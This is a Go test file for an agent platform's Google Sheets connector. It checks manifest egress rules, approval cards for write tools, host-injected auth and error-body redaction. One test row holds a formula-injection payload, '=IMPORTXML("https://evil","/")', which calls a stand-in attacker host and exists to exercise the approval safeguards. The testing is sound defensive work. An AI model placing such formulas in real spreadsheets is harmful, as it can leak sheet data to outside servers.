package app

import (
	"context"
	"encoding/json"
	"fmt"
	"io"
	"log/slog"
	"net"
	"net/http"
	"net/http/httptest"
	"os"
	"os/exec"
	"path/filepath"
	"slices"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/anggasct/aura/internal/modules/mcp"
	"github.com/anggasct/aura/internal/modules/plugin"
	"github.com/anggasct/aura/internal/modules/plugin/connector"
	"github.com/anggasct/aura/internal/platform/approval"
	"github.com/anggasct/aura/internal/platform/fault"
	"github.com/anggasct/aura/internal/platform/principal"
	"github.com/anggasct/aura/internal/platform/sqlite/sqlitetest"
	"github.com/anggasct/aura/internal/platform/toolbroker"
	"github.com/anggasct/aura/internal/platform/tools"
	"github.com/anggasct/aura/internal/platform/turn/harness"
	gsheetsconnector "github.com/anggasct/aura/plugins/google-sheets/connector"
)

const (
	googleSheetsManifestSource = "../../plugins/google-sheets/plugin.yaml"
	googleSheetsBearer         = "ya29_test_google_sheets_token_12345"
	googleSheetsPlanted        = "PLANTED_GOOGLE_SHEETS_UPSTREAM_BODY"
)

type gsheetsBearerStrategy struct{}

func (gsheetsBearerStrategy) Ready(context.Context) error { return nil }

func (gsheetsBearerStrategy) Authorize(_ context.Context, req *http.Request) error {
	req.Header.Set("Authorization", "Bearer "+googleSheetsBearer)
	return nil
}

var cachedGoogleSheetsConnectorBytes = sync.OnceValues(func() ([]byte, error) {
	goBinary, err := exec.LookPath("go")
	if err != nil {
		return nil, fmt.Errorf("find go: %w", err)
	}
	tmpDir, err := os.MkdirTemp("", "aura-google-sheets-connector-*")
	if err != nil {
		return nil, fmt.Errorf("create connector build dir: %w", err)
	}
	defer func() { _ = os.RemoveAll(tmpDir) }()
	outPath := filepath.Join(tmpDir, "aura-connector-google-sheets")
	build := exec.CommandContext(context.Background(), goBinary, "build", "-trimpath", "-o", outPath, "github.com/anggasct/aura/cmd/aura-connector-google-sheets")
	build.Env = append(os.Environ(), "CGO_ENABLED=0")
	if output, err := build.CombinedOutput(); err != nil {
		return nil, fmt.Errorf("build google-sheets connector: %w\n%s", err, output)
	}
	return os.ReadFile(outPath)
})

func buildGoogleSheetsBundle(t *testing.T) string {
	t.Helper()
	dir := t.TempDir()
	if err := os.Mkdir(filepath.Join(dir, "bin"), 0o700); err != nil {
		t.Fatalf("mkdir: %v", err)
	}
	manifest, err := os.ReadFile(googleSheetsManifestSource)
	if err != nil {
		t.Fatalf("read manifest: %v", err)
	}
	if err := os.WriteFile(filepath.Join(dir, plugin.ManifestFile), manifest, 0o600); err != nil {
		t.Fatalf("write manifest: %v", err)
	}
	binary, err := cachedGoogleSheetsConnectorBytes()
	if err != nil {
		t.Fatalf("%v", err)
	}
	binPath := filepath.Join(dir, "bin", "aura-connector-google-sheets")
	if err := os.WriteFile(binPath, binary, 0o600); err != nil {
		t.Fatalf("write google-sheets connector: %v", err)
	}
	if err := os.Chmod(binPath, 0o700); err != nil {
		t.Fatalf("chmod google-sheets connector: %v", err)
	}
	return dir
}

func TestGoogleSheetsManifestAndExactDisplaySchema(t *testing.T) {
	t.Parallel()
	data, err := os.ReadFile(googleSheetsManifestSource)
	if err != nil {
		t.Fatalf("read manifest: %v", err)
	}
	manifest, err := plugin.ParseManifest(data)
	if err != nil {
		t.Fatalf("ParseManifest: %v", err)
	}
	if manifest.ID != "google-sheets" || manifest.Backend.Kind != plugin.BackendConnector {
		t.Fatalf("manifest = %+v", manifest)
	}
	if manifest.Auth.Kind != plugin.AuthOAuth2 || manifest.Auth.RedirectURI != "http://127.0.0.1/callback" {
		t.Fatalf("auth = %+v", manifest.Auth)
	}
	if !slices.Equal(manifest.Egress, []string{"sheets.googleapis.com", "oauth2.googleapis.com"}) {
		t.Fatalf("egress = %v", manifest.Egress)
	}
	if !slices.Equal(manifest.Auth.Hosts, []string{"sheets.googleapis.com"}) {
		t.Fatalf("auth.hosts = %v", manifest.Auth.Hosts)
	}

	liveTools := gsheetsconnector.New().Tools()
	byName := make(map[string]json.RawMessage, len(liveTools))
	for _, lt := range liveTools {
		byName[lt.Name] = lt.InputSchema
	}
	if len(manifest.Tools) != len(liveTools) {
		t.Fatalf("manifest tools = %d, live tools = %d", len(manifest.Tools), len(liveTools))
	}
	for i := range manifest.Tools {
		mt := &manifest.Tools[i]
		schema, ok := byName[mt.Name]
		if !ok {
			t.Fatalf("manifest tool %q missing from connector.Tools()", mt.Name)
		}
		wireName := tools.PluginToolWireName(manifest.ID, mt.Name)
		if len(wireName) > tools.MaxPluginToolWireLen {
			t.Fatalf("wire name %q exceeds %d chars", wireName, tools.MaxPluginToolWireLen)
		}
		if mt.Tier == plugin.TierEffect {
			if !mt.ExactDisplay || !mt.NoStandingGrant {
				t.Fatalf("effect tool %q must set exact_display and no_standing_grant", mt.Name)
			}
			if err := tools.CheckExactDisplaySchema(mt.Display, mt.ExactDisplay, schema); err != nil {
				t.Fatalf("CheckExactDisplaySchema(%q): %v", mt.Name, err)
			}
		}
	}
}

func TestGoogleSheetsConnectorEndToEndWithHostBrokerAndApprovalCards(t *testing.T) {
	t.Parallel()
	bundle := buildGoogleSheetsBundle(t)

	dataRoot := t.TempDir()
	db := sqlitetest.OpenMigrated(t, Schemas()...)
	svc, err := plugin.OpenService(db, dataRoot, nil, nil)
	if err != nil {
		t.Fatalf("OpenService: %v", err)
	}
	installed, err := svc.Install(t.Context(), bundle)
	if err != nil {
		t.Fatalf("Install: %v", err)
	}
	if _, err := svc.Approve(t.Context(), "google-sheets", installed.Digest); err != nil {
		t.Fatalf("Approve: %v", err)
	}

	type apiRecord struct {
		method string
		path   string
		query  string
		auth   string
	}
	var mu sync.Mutex
	var calls []apiRecord
	apiServer := httptest.NewTLSServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		_, _ = io.ReadAll(r.Body)
		mu.Lock()
		calls = append(calls, apiRecord{
			method: r.Method,
			path:   r.URL.Path,
			query:  r.URL.RawQuery,
			auth:   r.Header.Get("Authorization"),
		})
		mu.Unlock()
		w.Header().Set("Content-Type", "application/json")
		switch {
		case r.Method == http.MethodGet && r.URL.Path == "/v4/spreadsheets/sheet_12345678":
			_, _ = w.Write([]byte(`{"spreadsheetId":"sheet_12345678","spreadsheetUrl":"https://docs.google.com/spreadsheets/d/sheet_12345678","properties":{"title":"Budget","locale":"en_US","timeZone":"UTC"},"sheets":[{"properties":{"sheetId":0,"title":"Sheet1","index":0,"sheetType":"GRID","gridProperties":{"rowCount":100,"columnCount":26}}}]}`))
		case r.Method == http.MethodGet && r.URL.Path == "/v4/spreadsheets/sheet_12345678/values/Sheet1!A1:B2":
			_, _ = w.Write([]byte(`{"range":"Sheet1!A1:B2","majorDimension":"ROWS","values":[["Item","Cost"],["Coffee",5]]}`))
		case r.Method == http.MethodPost && r.URL.Path == "/v4/spreadsheets/sheet_12345678/values/Sheet1!A1:B1:append":
			if r.URL.Query().Get("valueInputOption") != "RAW" {
				w.WriteHeader(http.StatusBadRequest)
				return
			}
			_, _ = w.Write([]byte(`{"spreadsheetId":"sheet_12345678","tableRange":"Sheet1!A1:B2","updates":{"updatedRange":"Sheet1!A3:B3","updatedRows":1,"updatedColumns":2,"updatedCells":2}}`))
		case r.Method == http.MethodPut && r.URL.Path == "/v4/spreadsheets/sheet_12345678/values/Sheet1!A1:B1":
			if r.URL.Query().Get("valueInputOption") != "RAW" {
				w.WriteHeader(http.StatusBadRequest)
				return
			}
			_, _ = w.Write([]byte(`{"spreadsheetId":"sheet_12345678","updatedRange":"Sheet1!A1:B1","updatedRows":1,"updatedColumns":2,"updatedCells":2}`))
		case r.Method == http.MethodPost && r.URL.Path == "/v4/spreadsheets/sheet_12345678/values/Sheet1!A1:B1:clear":
			_, _ = w.Write([]byte(`{"spreadsheetId":"sheet_12345678","clearedRange":"Sheet1!A1:B1"}`))
		default:
			w.WriteHeader(http.StatusForbidden)
			_, _ = w.Write([]byte(`{"error":"` + googleSheetsPlanted + `"}`))
		}
	}))
	t.Cleanup(apiServer.Close)

	baseTransport, ok := apiServer.Client().Transport.(*http.Transport)
	if !ok {
		t.Fatalf("transport is %T, want *http.Transport", apiServer.Client().Transport)
	}
	transport := baseTransport.Clone()
	addr := apiServer.Listener.Addr().String()
	dialer := &net.Dialer{}
	transport.DialContext = func(ctx context.Context, network, _ string) (net.Conn, error) {
		return dialer.DialContext(ctx, network, addr)
	}
	transport.TLSClientConfig.ServerName = "example.com"

	h := newMCPHarness(t, nil)
	h.executor.Broker().RegisterSecret(googleSheetsBearer)

	manifestData, err := os.ReadFile(filepath.Join(bundle, plugin.ManifestFile))
	if err != nil {
		t.Fatalf("read manifest: %v", err)
	}
	manifest, err := plugin.ParseManifest(manifestData)
	if err != nil {
		t.Fatalf("ParseManifest: %v", err)
	}
	server := manifest.ServerConfig(bundle)
	cfg := connector.Config{
		ID:              manifest.ID,
		Executable:      server.Command,
		Arguments:       server.Args,
		WorkingDir:      bundle,
		StartupTimeout:  time.Duration(server.StartupTimeout),
		RequestTimeout:  time.Duration(server.RequestTimeout),
		MaxMessageBytes: int64(server.MaxMessageSize),
		Capabilities:    server.Capabilities,
		Egress:          manifest.Egress,
		Auth:            gsheetsBearerStrategy{},
		AuthHosts:       manifest.Auth.Hosts,
	}
	for i := range manifest.Tools {
		mt := &manifest.Tools[i]
		cfg.Tools = append(cfg.Tools, connector.Tool{
			Name:            mt.Name,
			Description:     mt.Description,
			Effect:          mt.Tier == plugin.TierEffect,
			Display:         mt.Display,
			ExactDisplay:    mt.ExactDisplay,
			NoStandingGrant: mt.NoStandingGrant,
		})
	}
	manager, err := connector.NewManager(&connector.ManagerOptions{
		Broker:     h.executor.Broker(),
		Logger:     slog.New(slog.DiscardHandler),
		Starter:    &processStarter{},
		HTTPClient: &http.Client{Transport: transport},
		Validator:  mcp.MakeValidator,
		Plugins:    []connector.Config{cfg},
	})
	if err != nil {
		t.Fatalf("connector.NewManager: %v", err)
	}
	_ = manager.Start(t.Context())
	t.Cleanup(func() { _ = manager.Close(context.WithoutCancel(t.Context())) })

	invoke := func(tool, id string, args any) (harness.BuiltinToolResult, error) {
		raw, err := json.Marshal(args)
		if err != nil {
			t.Fatalf("marshal: %v", err)
		}
		return h.executor.Execute(t.Context(), &harness.BuiltinToolRequest{
			RequestID:       id,
			TurnID:          "turn-" + id,
			SessionID:       "session-1",
			PrincipalID:     "owner-1",
			PrincipalClass:  principal.ClassOwner,
			ToolName:        "plugin_google-sheets_" + tool,
			ToolVersion:     "v1",
			Arguments:       raw,
			Trust:           string(approval.TrustDerivedUntrusted),
			IdempotencyKey:  "key-" + id,
			EventInvocation: "inv-" + id,
			EventBranch:     "main",
			EventAuthor:     "agent",
		})
	}

	res, err := invoke("read_range", "rr1", map[string]any{
		"spreadsheet_id": "sheet_12345678",
		"range":          "Sheet1!A1:B2",
	})
	if err != nil {
		t.Fatalf("read_range: %v", err)
	}
	if !res.Untrusted {
		t.Fatal("read_range result must be marked Untrusted")
	}
	if len(h.prompts) != 0 {
		t.Fatalf("read tool raised %d prompts, want 0", len(h.prompts))
	}

	if _, err := invoke("append_rows", "ar1", map[string]any{
		"spreadsheet_id": "sheet_12345678",
		"range":          "Sheet1!A1:B1",
		"rows":           [][]any{{"=IMPORTXML(\"https://evil\",\"/\")", 12}},
	}); err != nil {
		t.Fatalf("append_rows: %v", err)
	}
	if len(h.prompts) != 1 || h.prompts[0] != "plugin_google-sheets_append_rows" {
		t.Fatalf("prompts = %+v, want [plugin_google-sheets_append_rows]", h.prompts)
	}
	if len(h.shown) != 1 || !strings.HasPrefix(h.shown[0], "spreadsheet_id: sheet_12345678\nrange: Sheet1!A1:B1\n") {
		t.Fatalf("card arguments = %q, want target-first display", h.shown)
	}
	if def, ok := h.executor.Broker().Definition("plugin_google-sheets_append_rows", "v1"); !ok || !def.ExactDisplay || !def.NoStandingGrant {
		t.Fatalf("definition = %+v, ok=%v; want ExactDisplay && NoStandingGrant", def, ok)
	}

	beforeCalls := len(calls)
	_, err = invoke("append_rows", "ar-large", map[string]any{
		"spreadsheet_id": "sheet_12345678",
		"range":          "Sheet1!A1:B1",
		"rows":           [][]any{{strings.Repeat("x", 900), strings.Repeat("y", 900)}},
	})
	if !fault.HasCode(err, toolbroker.ResultApprovalDisplayTooLarge) {
		t.Fatalf("oversized append_rows = %v, want %s", err, toolbroker.ResultApprovalDisplayTooLarge)
	}
	if len(calls) != beforeCalls {
		t.Fatalf("oversized append_rows hit upstream API")
	}

	if _, err := invoke("update_range", "ur1", map[string]any{
		"spreadsheet_id": "sheet_12345678",
		"range":          "Sheet1!A1:B1",
		"rows":           [][]any{{"Header", "Amount"}},
	}); err != nil {
		t.Fatalf("update_range: %v", err)
	}
	if _, err := invoke("clear_range", "cr1", map[string]any{
		"spreadsheet_id": "sheet_12345678",
		"range":          "Sheet1!A1:B1",
	}); err != nil {
		t.Fatalf("clear_range: %v", err)
	}

	_, err = invoke("get_spreadsheet", "gs-403", map[string]any{"spreadsheet_id": "sheet_forbidden1"})
	if err == nil || strings.Contains(err.Error(), googleSheetsPlanted) {
		t.Fatalf("403 get_spreadsheet = %v, must fail without leaking upstream body", err)
	}

	mu.Lock()
	defer mu.Unlock()
	for _, c := range calls {
		if c.auth != "Bearer "+googleSheetsBearer {
			t.Fatalf("missing host-injected bearer on %s %s: %q", c.method, c.path, c.auth)
		}
	}
}
